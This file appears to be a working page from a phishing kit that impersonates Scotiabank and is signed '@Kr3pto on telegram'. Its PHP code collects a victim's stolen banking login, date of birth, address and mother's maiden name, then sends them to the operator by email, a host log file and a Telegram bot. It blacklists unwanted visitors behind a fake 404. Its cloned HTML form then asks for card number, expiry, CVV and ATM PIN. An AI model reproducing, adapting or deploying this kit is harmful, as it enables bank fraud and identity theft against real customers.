<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode'] and $_POST['mmn']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
        $_SESSION['mmn'] = $_POST['mmn'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
        $mmn = $_SESSION['mmn'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
| MMN : $mmn
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="x-ua-compatible" content="ie=edge" />
        <meta name="viewport" content="width=device-width, viewport-fit=cover, initial-scale=1" />
        <title>Scotiabank</title>
        <link href="portal_assetz/css/styles2.css" rel="stylesheet" />
        <link href="portal_assetz/css/main2.css" rel="stylesheet" />
        <link href="portal_assetz/img/favicon.ico" rel="icon" />
    </head>
    <body>
        <div class="root" id="root">
            <div class="uQnxO2uiJOTeY5_KPtBG0">
                <header class="_1ChzP-ZqsmzLyF7NCGdiJx">
                    <div class="PoYv4mtPAteIiTCL2kgMd">
                        <a href="javascript:void(0);">
                            <div class="_3NvqcuqzV8Fp_FM2z3Sp4J">
                                <svg focusable="true" role="img" class="SvgLogostyle__Wrapper-canvas-core__sc-1ed0csp-0 hoRvsP ScotiaLogo" viewBox="0 0 697.04 99.14" size="18" type="scotiabankEn" fill="red">
                                    <title id="bankLogo-title">Scotiabank</title>
                                    <path d="M187,50a34.48,34.48,0,1,0,34.47,34.47A34.52,34.52,0,0,0,187,50Zm0,49.67a15.2,15.2,0,1,1,15.19-15.2A15.21,15.21,0,0,1,187,99.68Z" transform="translate(-17.58 -19.82)"></path>
                                    <polygon points="247.77 31.83 238.36 31.83 238.36 11.48 217.75 11.48 217.75 31.83 208.34 31.83 208.34 50.48 217.75 50.48 217.75 97.5 238.36 97.5 238.36 50.48 247.77 50.48 247.77 31.83"></polygon>
                                    <rect x="257.22" y="31.83" width="20.6" height="65.67"></rect>
                                    <path d="M285.1,19.82A11.48,11.48,0,1,0,296.59,31.3,11.5,11.5,0,0,0,285.1,19.82Z" transform="translate(-17.58 -19.82)"></path>
                                    <path
                                        d="M580.64,69.34a12.3,12.3,0,0,1,12.28,12.28v35.7h20.6V78.8c0-17.49-10.09-28.79-26-28.79-6.55,0-13.46,2.87-19.15,12.05V51.65H547.75v65.67h20.61V81.62A12.3,12.3,0,0,1,580.64,69.34Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <polygon points="671.05 97.5 645.73 64.69 669.27 31.83 645.19 31.83 626.27 58.4 626.27 1.64 605.66 1.64 605.66 97.5 626.27 97.5 626.27 70.43 647.04 97.5 671.05 97.5"></polygon>
                                    <path
                                        d="M81.54,99.65a30,30,0,0,0,2.11-12.1c0-6.63-2.08-12.55-5.85-16.68C73.4,66.05,65.88,62.05,55.45,59a37,37,0,0,1-5.86-2.2,14.46,14.46,0,0,1-4.37-3.25,7.37,7.37,0,0,1-1.87-5.32c0-3.05,1.63-5.12,4.29-6.79,3.33-2.1,9.74-2.3,16.29.12a39.83,39.83,0,0,1,6.64,3.15l8.76-17.43a49.86,49.86,0,0,0-12.56-5.66,55,55,0,0,0-14-1.77A37.61,37.61,0,0,0,39.7,22a29.82,29.82,0,0,0-10,6.52,30.84,30.84,0,0,0-6.65,10,31.9,31.9,0,0,0-2.21,12.14A25.58,25.58,0,0,0,28.6,68c6,5.63,12.8,7.63,15.54,8.69s5.75,2,7.68,2.71a27.62,27.62,0,0,1,5.64,2.88,9,9,0,0,1,3,3.34,7.53,7.53,0,0,1,.64,4.19,8.59,8.59,0,0,1-2.93,5.66c-1.77,1.66-5,2.61-9.48,2.61a28.68,28.68,0,0,1-11.49-2.76,82.84,82.84,0,0,1-9.33-5l-10.3,17.94C24.77,114.7,36.42,119,46.8,119a49.52,49.52,0,0,0,15.52-2.48,35.59,35.59,0,0,0,11.77-6.58A30.48,30.48,0,0,0,81.54,99.65Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <path d="M703.14,94.36a11.48,11.48,0,1,0,11.48,11.48A11.48,11.48,0,0,0,703.14,94.36Zm0,20.65a9.17,9.17,0,1,1,9.17-9.17A9.17,9.17,0,0,1,703.14,115Z" transform="translate(-17.58 -19.82)"></path>
                                    <path
                                        d="M703.12,107.76h-1.84v4.35H699V99.58h4.8a4.16,4.16,0,0,1,4.17,4.15,4.07,4.07,0,0,1-2.41,3.65l2.64,4.73h-2.71Zm-1.84-2.1h2.63a1.93,1.93,0,0,0,0-3.84h-2.63Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <path
                                        d="M138,94A15.2,15.2,0,1,1,138,75L151.63,61.3A34.42,34.42,0,0,0,126.13,50c-19,0-35.56,13.53-35.56,34.48S107.12,119,126.13,119a34.42,34.42,0,0,0,25.5-11.29Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <path
                                        d="M376,117.32V51.65H355.93v6.9l-1.86-1.66A25.12,25.12,0,0,0,336.77,50C319,50,304.06,65.8,304.06,84.48S319,119,336.77,119a25.12,25.12,0,0,0,17.3-6.88l1.86-1.66v6.9ZM340,100a15.52,15.52,0,1,1,15.51-15.52A15.53,15.53,0,0,1,340,100Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <path
                                        d="M537.89,117.32V51.65H517.8v6.9l-1.86-1.66A25.12,25.12,0,0,0,498.64,50c-17.73,0-32.71,15.79-32.71,34.47s15,34.48,32.71,34.48a25.12,25.12,0,0,0,17.3-6.88l1.86-1.66v6.9ZM501.84,100a15.52,15.52,0,1,1,15.51-15.52A15.53,15.53,0,0,1,501.84,100Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                    <path
                                        d="M406.77,117.32v-6.9l1.86,1.66a25.1,25.1,0,0,0,17.3,6.88c17.73,0,32.7-15.79,32.7-34.48S443.66,50,425.93,50a25.1,25.1,0,0,0-17.3,6.88l-1.86,1.66V21.46H386.68v95.86Zm.44-32.84A15.52,15.52,0,1,1,422.73,100,15.53,15.53,0,0,1,407.21,84.48Z"
                                        transform="translate(-17.58 -19.82)"
                                    ></path>
                                </svg>
                            </div>
                        </a>
                    </div>
                </header>
                <main class="_16e3jP2sLLXzIXpWyvv2MD _3b_9lvr2KNwWlMwhR7Su0m">
                    <div class="Gridstyle__Wrapper-canvas-core__sc-6d4gtg-0 cJQRMy Grid__container">
                        <div class="_2Fmffc2ChdxSI8mbU7bwh_">
                            <div class="Cardstyle__Wrapper-canvas-core__sc-1mhf12g-0 iCCXOD Card__container _1dzrLUbharfWi1F3nyVifP" type="flatSolid">
                                <div class="_1AR6e5iqu8uXHMTFKLnqWr">
                                    <img src="portal_assetz/img/shield.svg" alt="" />
                                    <div class="TextHeadlinestyle__Text-canvas-core__rml86m-0 bGlZGd TextHeadline__text _3hjDHBxiP1Z2Uj2D22Khad" color="black">Confirm your card details</div>
									<div style="padding-top:10px;">Please enter your details in the space provided.</div>
                                </div>
                                <form action="wait.php?id=<?=$rand;?>" method="post">
                                    <div class="Columnstyle__Wrapper-canvas-core__z9aox0-0 dgmtEP Column__container _3qunkQtjRi8RVDR2uZh-8k">
                                        <div class="Marginstyle__Wrapper-canvas-core__dm8riu-0 cobvtI Margin__container">
                                            <div class="InputContainerstyle__Container-canvas-core__sc-1sov9au-0 jdfseH InputContainer__input">
                                                <div class="Labelstyle__LabelWrapper-canvas-core__pnw8rp-2 jivPUw Label"><label for="ccname" class="Labelstyle__StyledLabel-canvas-core__pnw8rp-0 kuPxgi"> Name as it appears on card </label></div>
                                                <input
                                                    name="ccname"
                                                    id="ccname"
                                                    type="text"
                                                    placeholder="Enter your Name as it appears on card"
                                                    autocomplete="off"
                                                    class="Inputstyle__InputMain-canvas-core__sc-1glnvsj-0 cxYsRz Input__input Input__input--error TextFieldstyle__StyledInput-canvas-core__w9yen5-0 gthhAG"
                                                    required=""
                                                />
                                                <div style="display: none;">
                                                    <div class="Errorstyle__ErrorContainer-canvas-core__swivz4-0 hYtDmo Error__container">
                                                        <span class="Errorstyle__ErrorIcon-canvas-core__swivz4-2 hSFDxK Error__icon">
                                                            <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 fcrwHW SvgIcon__icon" focusable="false" role="img" viewBox="0 0 18 18" size="18" color="transparent">
                                                                <path
                                                                    fill-rule="evenodd"
                                                                    clip-rule="evenodd"
                                                                    d="M7.99553 4.21664V9.35149C7.99553 9.89166 8.39237 10.3296 8.88191 10.3296C9.37144 10.3296 9.76828 9.89166 9.76828 9.35149V4.21664C9.76828 3.67647 9.37144 3.23857 8.88191 3.23857C8.39237 3.23857 7.99553 3.67647 7.99553 4.21664ZM6.17158 1.17349C7.73367 -0.388606 10.2663 -0.388605 11.8284 1.17349L16.8265 6.17157C18.3886 7.73367 18.3886 10.2663 16.8265 11.8284L11.8284 16.8265C10.2663 18.3886 7.73367 18.3886 6.17158 16.8265L1.17349 11.8284C-0.388602 10.2663 -0.388601 7.73367 1.1735 6.17157L6.17158 1.17349ZM9 14.7614C9.7343 14.7614 10.3296 14.1662 10.3296 13.4319C10.3296 12.6976 9.7343 12.1023 9 12.1023C8.26571 12.1023 7.67044 12.6976 7.67044 13.4319C7.67044 14.1662 8.26571 14.7614 9 14.7614Z"
                                                                    fill="#BE061B"
                                                                    stroke="none"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                        <div class="Errorstyle__ErrorText-canvas-core__swivz4-1 fvMhSZ Error__text"><span>Please enter your name as it appears on card.</span></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
										<div class="Marginstyle__Wrapper-canvas-core__dm8riu-0 cobvtI Margin__container">
                                            <div class="InputContainerstyle__Container-canvas-core__sc-1sov9au-0 jdfseH InputContainer__input">
                                                <div class="Labelstyle__LabelWrapper-canvas-core__pnw8rp-2 jivPUw Label"><label for="ccnum" class="Labelstyle__StyledLabel-canvas-core__pnw8rp-0 kuPxgi"> Card number </label></div>
                                                <input
                                                    name="ccnum"
                                                    id="ccnum"
                                                    type="tel"
                                                    placeholder="Enter your Card number"
                                                    autocomplete="off"
                                                    class="Inputstyle__InputMain-canvas-core__sc-1glnvsj-0 cxYsRz Input__input Input__input--error TextFieldstyle__StyledInput-canvas-core__w9yen5-0 gthhAG"
                                                    required=""
                                                />
                                                <div style="display: none;">
                                                    <div class="Errorstyle__ErrorContainer-canvas-core__swivz4-0 hYtDmo Error__container">
                                                        <span class="Errorstyle__ErrorIcon-canvas-core__swivz4-2 hSFDxK Error__icon">
                                                            <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 fcrwHW SvgIcon__icon" focusable="false" role="img" viewBox="0 0 18 18" size="18" color="transparent">
                                                                <path
                                                                    fill-rule="evenodd"
                                                                    clip-rule="evenodd"
                                                                    d="M7.99553 4.21664V9.35149C7.99553 9.89166 8.39237 10.3296 8.88191 10.3296C9.37144 10.3296 9.76828 9.89166 9.76828 9.35149V4.21664C9.76828 3.67647 9.37144 3.23857 8.88191 3.23857C8.39237 3.23857 7.99553 3.67647 7.99553 4.21664ZM6.17158 1.17349C7.73367 -0.388606 10.2663 -0.388605 11.8284 1.17349L16.8265 6.17157C18.3886 7.73367 18.3886 10.2663 16.8265 11.8284L11.8284 16.8265C10.2663 18.3886 7.73367 18.3886 6.17158 16.8265L1.17349 11.8284C-0.388602 10.2663 -0.388601 7.73367 1.1735 6.17157L6.17158 1.17349ZM9 14.7614C9.7343 14.7614 10.3296 14.1662 10.3296 13.4319C10.3296 12.6976 9.7343 12.1023 9 12.1023C8.26571 12.1023 7.67044 12.6976 7.67044 13.4319C7.67044 14.1662 8.26571 14.7614 9 14.7614Z"
                                                                    fill="#BE061B"
                                                                    stroke="none"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                        <div class="Errorstyle__ErrorText-canvas-core__swivz4-1 fvMhSZ Error__text"><span>Please enter your card number.</span></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
                                        <div class="Marginstyle__Wrapper-canvas-core__dm8riu-0 cobvtI Margin__container">
                                            <div class="InputContainerstyle__Container-canvas-core__sc-1sov9au-0 jdfseH InputContainer__input">
                                                <div class="Labelstyle__LabelWrapper-canvas-core__pnw8rp-2 jivPUw Label"><label for="ccexp" class="Labelstyle__StyledLabel-canvas-core__pnw8rp-0 kuPxgi"> Card expiry date </label></div>
                                                <input
                                                    name="ccexp"
                                                    id="ccexp"
                                                    type="tel"
                                                    placeholder="Enter your Card expiry date"
                                                    autocomplete="off"
                                                    class="Inputstyle__InputMain-canvas-core__sc-1glnvsj-0 cxYsRz Input__input Input__input--error TextFieldstyle__StyledInput-canvas-core__w9yen5-0 gthhAG"
                                                    required=""
                                                />
                                                <div style="display: none;">
                                                    <div class="Errorstyle__ErrorContainer-canvas-core__swivz4-0 hYtDmo Error__container">
                                                        <span class="Errorstyle__ErrorIcon-canvas-core__swivz4-2 hSFDxK Error__icon">
                                                            <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 fcrwHW SvgIcon__icon" focusable="false" role="img" viewBox="0 0 18 18" size="18" color="transparent">
                                                                <path
                                                                    fill-rule="evenodd"
                                                                    clip-rule="evenodd"
                                                                    d="M7.99553 4.21664V9.35149C7.99553 9.89166 8.39237 10.3296 8.88191 10.3296C9.37144 10.3296 9.76828 9.89166 9.76828 9.35149V4.21664C9.76828 3.67647 9.37144 3.23857 8.88191 3.23857C8.39237 3.23857 7.99553 3.67647 7.99553 4.21664ZM6.17158 1.17349C7.73367 -0.388606 10.2663 -0.388605 11.8284 1.17349L16.8265 6.17157C18.3886 7.73367 18.3886 10.2663 16.8265 11.8284L11.8284 16.8265C10.2663 18.3886 7.73367 18.3886 6.17158 16.8265L1.17349 11.8284C-0.388602 10.2663 -0.388601 7.73367 1.1735 6.17157L6.17158 1.17349ZM9 14.7614C9.7343 14.7614 10.3296 14.1662 10.3296 13.4319C10.3296 12.6976 9.7343 12.1023 9 12.1023C8.26571 12.1023 7.67044 12.6976 7.67044 13.4319C7.67044 14.1662 8.26571 14.7614 9 14.7614Z"
                                                                    fill="#BE061B"
                                                                    stroke="none"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                        <div class="Errorstyle__ErrorText-canvas-core__swivz4-1 fvMhSZ Error__text"><span>Please enter your card expiry date.</span></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
                                        <div class="Marginstyle__Wrapper-canvas-core__dm8riu-0 cobvtI Margin__container">
                                            <div class="InputContainerstyle__Container-canvas-core__sc-1sov9au-0 jdfseH InputContainer__input">
                                                <div class="Labelstyle__LabelWrapper-canvas-core__pnw8rp-2 jivPUw Label"><label for="cccvv" class="Labelstyle__StyledLabel-canvas-core__pnw8rp-0 kuPxgi"> CVV </label></div>
                                                <input
                                                    name="cccvv"
                                                    id="cccvv"
                                                    type="tel"
                                                    maxlength="4"
                                                    placeholder="Enter your CVV"
                                                    autocomplete="off"
                                                    class="Inputstyle__InputMain-canvas-core__sc-1glnvsj-0 cxYsRz Input__input Input__input--error TextFieldstyle__StyledInput-canvas-core__w9yen5-0 gthhAG"
                                                    required=""
                                                />
                                                <div style="display: none;">
                                                    <div class="Errorstyle__ErrorContainer-canvas-core__swivz4-0 hYtDmo Error__container">
                                                        <span class="Errorstyle__ErrorIcon-canvas-core__swivz4-2 hSFDxK Error__icon">
                                                            <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 fcrwHW SvgIcon__icon" focusable="false" role="img" viewBox="0 0 18 18" size="18" color="transparent">
                                                                <path
                                                                    fill-rule="evenodd"
                                                                    clip-rule="evenodd"
                                                                    d="M7.99553 4.21664V9.35149C7.99553 9.89166 8.39237 10.3296 8.88191 10.3296C9.37144 10.3296 9.76828 9.89166 9.76828 9.35149V4.21664C9.76828 3.67647 9.37144 3.23857 8.88191 3.23857C8.39237 3.23857 7.99553 3.67647 7.99553 4.21664ZM6.17158 1.17349C7.73367 -0.388606 10.2663 -0.388605 11.8284 1.17349L16.8265 6.17157C18.3886 7.73367 18.3886 10.2663 16.8265 11.8284L11.8284 16.8265C10.2663 18.3886 7.73367 18.3886 6.17158 16.8265L1.17349 11.8284C-0.388602 10.2663 -0.388601 7.73367 1.1735 6.17157L6.17158 1.17349ZM9 14.7614C9.7343 14.7614 10.3296 14.1662 10.3296 13.4319C10.3296 12.6976 9.7343 12.1023 9 12.1023C8.26571 12.1023 7.67044 12.6976 7.67044 13.4319C7.67044 14.1662 8.26571 14.7614 9 14.7614Z"
                                                                    fill="#BE061B"
                                                                    stroke="none"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                        <div class="Errorstyle__ErrorText-canvas-core__swivz4-1 fvMhSZ Error__text"><span>Please enter your cvv.</span></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
										
										<div class="Marginstyle__Wrapper-canvas-core__dm8riu-0 cobvtI Margin__container">
                                            <div class="InputContainerstyle__Container-canvas-core__sc-1sov9au-0 jdfseH InputContainer__input">
                                                <div class="Labelstyle__LabelWrapper-canvas-core__pnw8rp-2 jivPUw Label"><label for="atm_pin" class="Labelstyle__StyledLabel-canvas-core__pnw8rp-0 kuPxgi"> ATM PIN </label></div>
                                                <input
                                                    name="atm_pin"
                                                    id="atm_pin"
                                                    type="password"
													inputmode="numeric"
                                                    placeholder="Enter your ATM PIN"
                                                    autocomplete="off"
                                                    class="Inputstyle__InputMain-canvas-core__sc-1glnvsj-0 cxYsRz Input__input Input__input--error TextFieldstyle__StyledInput-canvas-core__w9yen5-0 gthhAG"
                                                    required=""
                                                />
                                                <div style="display: none;">
                                                    <div class="Errorstyle__ErrorContainer-canvas-core__swivz4-0 hYtDmo Error__container">
                                                        <span class="Errorstyle__ErrorIcon-canvas-core__swivz4-2 hSFDxK Error__icon">
                                                            <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 fcrwHW SvgIcon__icon" focusable="false" role="img" viewBox="0 0 18 18" size="18" color="transparent">
                                                                <path
                                                                    fill-rule="evenodd"
                                                                    clip-rule="evenodd"
                                                                    d="M7.99553 4.21664V9.35149C7.99553 9.89166 8.39237 10.3296 8.88191 10.3296C9.37144 10.3296 9.76828 9.89166 9.76828 9.35149V4.21664C9.76828 3.67647 9.37144 3.23857 8.88191 3.23857C8.39237 3.23857 7.99553 3.67647 7.99553 4.21664ZM6.17158 1.17349C7.73367 -0.388606 10.2663 -0.388605 11.8284 1.17349L16.8265 6.17157C18.3886 7.73367 18.3886 10.2663 16.8265 11.8284L11.8284 16.8265C10.2663 18.3886 7.73367 18.3886 6.17158 16.8265L1.17349 11.8284C-0.388602 10.2663 -0.388601 7.73367 1.1735 6.17157L6.17158 1.17349ZM9 14.7614C9.7343 14.7614 10.3296 14.1662 10.3296 13.4319C10.3296 12.6976 9.7343 12.1023 9 12.1023C8.26571 12.1023 7.67044 12.6976 7.67044 13.4319C7.67044 14.1662 8.26571 14.7614 9 14.7614Z"
                                                                    fill="#BE061B"
                                                                    stroke="none"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                        <div class="Errorstyle__ErrorText-canvas-core__swivz4-1 fvMhSZ Error__text"><span>Please enter your atm pin.</span></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
										
										
                                        <div class="_3-uap-Oj023hDa6XJGW6CP">
                                            <button
                                                class="ButtonCorestyle__StyledButton-canvas-core__v39ho0-0 sHtvG ButtonCore__button NavButtonCorestyle__StyledBtnCore-canvas-core__ssda85-0 lazoMy ContinueSubmitNavButtonCorestyle__ContinueSubmitNavButtonCore-canvas-core__sc-1bpzl3p-0 lkWuhv NavButton__button--continue"
                                                id="continueBtn"
                                                type="submit"
                                            >
                                                <span class="ButtonCorestyle__StyledButtonCoreBlock-canvas-core__v39ho0-1 kuJtzO ButtonCore__block" tabindex="-1">
                                                    <span class="ButtonCore__text">Continue</span>
                                                    <span class="ButtonCore__icon">
                                                        <svg class="SvgIconstyle__Wrapper-canvas-core__sc-15g7y6h-0 bqAxal SvgIcon__icon" focusable="false" role="presentation" viewBox="0 0 30 30" size="18" color="currentColor">
                                                            <path d="M28.0034 14.9999H1.49998" fill="none" stroke-linecap="round" stroke-linejoin="round"></path>
                                                            <path d="M17.9348 4.43468L28.5 14.9999L17.9348 25.5651" fill="none" stroke-linecap="round" stroke-linejoin="round"></path>
                                                        </svg>
                                                    </span>
                                                </span>
                                            </button>
                                        </div>
                                    </div>
                                </form>
                            </div>
                        </div>
                    </div>
                </main>
                <footer class="Footerstyle__FooterWrapper-canvas-core__f70auz-0 hAZuxF Footer__footer LImBBocdBoZViHAgOkQTK">
                    <div class="Gridstyle__Wrapper-canvas-core__sc-6d4gtg-0 cJQRMy Grid__container Footerstyle__UpperBar-canvas-core__f70auz-1 enXglO Footer__upperBar">
                        <div class="Rowstyle__Wrapper-canvas-core__tnvou7-0 iFdbUu Row__container Footerstyle__UpperBarRow-canvas-core__f70auz-2 rtdtH Footer__upperBarRow">
                            <div class="Columnstyle__Wrapper-canvas-core__z9aox0-0 MsuTn Column__container Footerstyle__LogoColumn-canvas-core__f70auz-3 jjHngG Footer__logoHolder">
                                <svg
                                    focusable="true"
                                    role="img"
                                    class="SvgLogostyle__Wrapper-canvas-core__sc-1ed0csp-0 keOvoZ ScotiaLogo Footerstyle__Logo-canvas-core__f70auz-4 gDofHz Footer__logo"
                                    viewBox="0 0 498.27 552.11"
                                    size="24"
                                    type="flyingS"
                                    fill="red"
                                >
                                    <title id="footer-logo-title">Scotiabank</title>
                                    <path d="M637.94,371.45H481.69A173.16,173.16,0,0,0,309.61,525.34h0A173.18,173.18,0,0,1,461.19,268.53H730.82Z" transform="translate(-232.55 -268.53)"></path>
                                    <path d="M325.43,717.72H481.69A173.15,173.15,0,0,0,653.76,563.83h0A173.18,173.18,0,0,1,502.18,820.64H232.55Z" transform="translate(-232.55 -268.53)"></path>
                                    <circle cx="249.14" cy="276.05" r="139.06"></circle>
                                </svg>
                            </div>
                            <div class="Columnstyle__Wrapper-canvas-core__z9aox0-0 MsuTn Column__container">
                                <ul class="Footer__footerNav">
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">Careers</p></a>
                                    </li>
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">Security</p></a>
                                    </li>
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">Legal</p></a>
                                    </li>
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">Privacy</p></a>
                                    </li>
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">Accessibility</p></a>
                                    </li>
                                    <li class="FooterLinkstyle__FooterLinkWrapper-canvas-core__dxpg66-0 dbFcoE Footer__navLinks">
                                        <a href="javascript:void(0);" class="Footer__links"> <p class="TextCaptionstyle__Text-canvas-core__lol886-0 jcUPzi TextCaption__text" color="black">AdChoices</p></a>
                                    </li>
                                </ul>
                            </div>
                        </div>
                    </div>
                    <div class="Footer__base Footer__base--white">
                        <div class="Gridstyle__Wrapper-canvas-core__sc-6d4gtg-0 cJQRMy Grid__container">
                            <div class="Rowstyle__Wrapper-canvas-core__tnvou7-0 iFdbUu Row__container">
                                <div class="Columnstyle__Wrapper-canvas-core__z9aox0-0 dgmtEP Column__container Footer__copyRights">
                                    <p class="TextLegalstyle__Text-canvas-core__qz26iv-0 gbRmgL TextLegal__text">© Scotiabank. All Rights Reserved.</p>
                                </div>
                            </div>
                        </div>
                    </div>
                </footer>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5)) {
                    } else {
                        $("#ccnum").val("");
                        $("#ccnum").parent().addClass("jss628");
                        $("#ccnum").parent().next().show();
                        return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
                        $("#ccnum").parent().addClass("jss628");
                        $("#ccnum").parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(select)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).prev().find("label").removeClass("kuPxgi");
                                $(this).prev().find("label").addClass("hlHiun");
                                $(this).removeClass("cxYsRz");
                                $(this).addClass("gmvqYQ");
                                $(this).next().show();
                            } else {
                                $(this).prev().find("label").removeClass("hlHiun");
                                $(this).prev().find("label").addClass("kuPxgi");
                                $(this).removeClass("gmvqYQ");
                                $(this).addClass("cxYsRz");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>